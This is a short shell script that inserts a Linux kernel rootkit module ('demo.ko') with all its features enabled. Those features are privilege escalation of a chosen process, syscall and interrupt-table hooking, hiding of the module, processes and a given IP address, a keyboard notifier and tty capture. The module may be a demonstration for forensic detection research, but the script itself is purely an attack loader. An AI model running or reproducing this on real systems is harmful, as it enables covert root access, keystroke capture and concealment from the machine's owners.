#!/bin/sh
if [ $# -lt 2 ]; then 
    echo "Not enough args. Usage: ./run_all.sh [target PID to elevate with shared creds] [IP address to filter from netstat]"
    exit 1

fi
echo "Process PID to elevate: $1"
echo "IP to hide: $2"
echo "Inserting rootkit with all functions enabled..."
insmod demo.ko afinfo=1 hook_syscall=1 hide_module=1 escalate_creds=1 hook_idt=1 keyboard_notifier=1 hide_process=1 malfind=1 netfilter=1 tty=1 target_pid=$1 filter_ip=$2
echo "Rootkit inserted."